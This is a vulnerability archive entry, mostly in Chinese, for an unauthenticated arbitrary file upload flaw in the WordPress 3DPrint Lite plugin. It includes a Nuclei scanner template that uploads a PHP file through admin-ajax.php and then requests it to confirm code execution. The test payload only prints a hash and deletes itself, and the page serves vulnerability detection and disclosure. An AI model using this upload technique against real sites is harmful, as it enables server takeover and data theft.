---
title: '3dprint-arbitrary-file-upload: WordPress 3DPrint Lite <1.9.1.5 - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: 3DPrint
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/3dprint-arbitrary-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/oW7nefozqG5X9X98V0uM8ETRU93fBQy92BhvWjptjzRHAqKsLXsbKDdpJYjvxpe6hyVTBXWAE2f4xS5zG3PUGVBxp37iLShbO6TY7R9H0H_KHbO_cbNFQEQpjJHPrFMXXSU
references:
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/3dprint-lite/3dprint-lite-1915-arbitrary-file-upload
- https://wpscan.com/vulnerability/c46ecd0d-a132-4ad6-b936-8acde3a09282/
- https://nvd.nist.gov/vuln/detail/CVE-2021-4436
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2021/CVE-2021-4436.yaml
- https://patchstack.com/database/wordpress/plugin/3dprint-lite/vulnerability/wordpress-3dprint-lite-plugin-1-9-1-4-unauthenticated-arbitrary-file-upload-vulnerability
- https://www.exploit-db.com/exploits/50321
- https://github.com/advisories/GHSA-v78v-jm8m-vmmw
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-3dprint-lite-arbitrary-file-upload-1-9-1-4/
- https://wpscan.com/plugin/3dprint-lite/
- https://github.com/j4k0m/3DPrint-Lite-1.9.1.4-File-Upload
---

# 3dprint-arbitrary-file-upload: WordPress 3DPrint Lite <1.9.1.5 - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oW7nefozqG5X9X98V0uM8ETRU93fBQy92BhvWjptjzRHAqKsLXsbKDdpJYjvxpe6hyVTBXWAE2f4xS5zG3PUGVBxp37iLShbO6TY7R9H0H_KHbO_cbNFQEQpjJHPrFMXXSU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：3DPrint
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress 3DPrint Lite plugin before 1.9.1.5 contains an arbitrary file upload vulnerability. The p3dlite_handle_upload AJAX action of the plugin does not have any authorization and does not check the uploaded file. An attacker can upload arbitrary files to the server, which in turn can be used to make the application execute file content as code, As a result, an attacker can possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: 3dprint-arbitrary-file-upload

info:
  name: WordPress 3DPrint Lite <1.9.1.5 - Arbitrary File Upload
  author: SecTheBit
  severity: high
  description: |
    WordPress 3DPrint Lite plugin before 1.9.1.5 contains an arbitrary file upload vulnerability. The p3dlite_handle_upload AJAX action of the plugin does not have any authorization and does not check the uploaded file. An attacker can upload arbitrary files to the server, which in turn can be used to make the application execute file content as code, As a result, an attacker can possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  remediation: Upgrade to 1.9.1.5 or later.
  reference:
    - https://wpscan.com/vulnerability/c46ecd0d-a132-4ad6-b936-8acde3a09282
    - https://www.exploit-db.com/exploits/50321
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 8.8
    cwe-id: CWE-434
  metadata:
    verified: true
    max-request: 2
  tags: wpscan,edb,wordpress,wp,wp-plugin,fileupload,intrusive,3dprint,vuln

variables:
  string: "3dprint-arbitrary-file-upload"

http:
  - raw:
      - |
        POST /wp-admin/admin-ajax.php HTTP/1.1
        Host: {{Hostname}}
        Accept-Encoding: gzip, deflate
        Content-Type: multipart/form-data; boundary=---------------------------54331109111293931601238262353

        -----------------------------54331109111293931601238262353
        Content-Disposition: form-data; name="action"

        p3dlite_handle_upload
        -----------------------------54331109111293931601238262353
        Content-Disposition: form-data; name="file"; filename={{randstr}}.php
        Content-Type: text/php

        <?php echo md5("{{string}}");unlink(__FILE__);?>
        -----------------------------54331109111293931601238262353--
      - |
        GET /wp-content/uploads/p3d/{{randstr}}.php HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        part: body_2
        words:
          - '{{md5(string)}}'
# digest: 490a0046304402200dd1de57a608841bd8482c167444d8369e0639f5021a11e7303e04595b0ba37702207ce7bd3b7dc8b3cb5e7fa0cdd1187872ec06f133bc19d2e8b68550a38d634f16:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_3dprint-arbitrary-file-upload-wordpress-3dprint-lite-1-9-1-5-arbitrary-file-upload.yaml`](../../pocs/2025/2025_3dprint-arbitrary-file-upload-wordpress-3dprint-lite-1-9-1-5-arbitrary-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/3dprint-arbitrary-file-upload.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/3dprint-lite/3dprint-lite-1915-arbitrary-file-upload
- https://wpscan.com/vulnerability/c46ecd0d-a132-4ad6-b936-8acde3a09282/
- https://nvd.nist.gov/vuln/detail/CVE-2021-4436
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2021/CVE-2021-4436.yaml
- https://patchstack.com/database/wordpress/plugin/3dprint-lite/vulnerability/wordpress-3dprint-lite-plugin-1-9-1-4-unauthenticated-arbitrary-file-upload-vulnerability
- https://www.exploit-db.com/exploits/50321
- https://github.com/advisories/GHSA-v78v-jm8m-vmmw
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-3dprint-lite-arbitrary-file-upload-1-9-1-4/
- https://wpscan.com/plugin/3dprint-lite/
- https://github.com/j4k0m/3DPrint-Lite-1.9.1.4-File-Upload
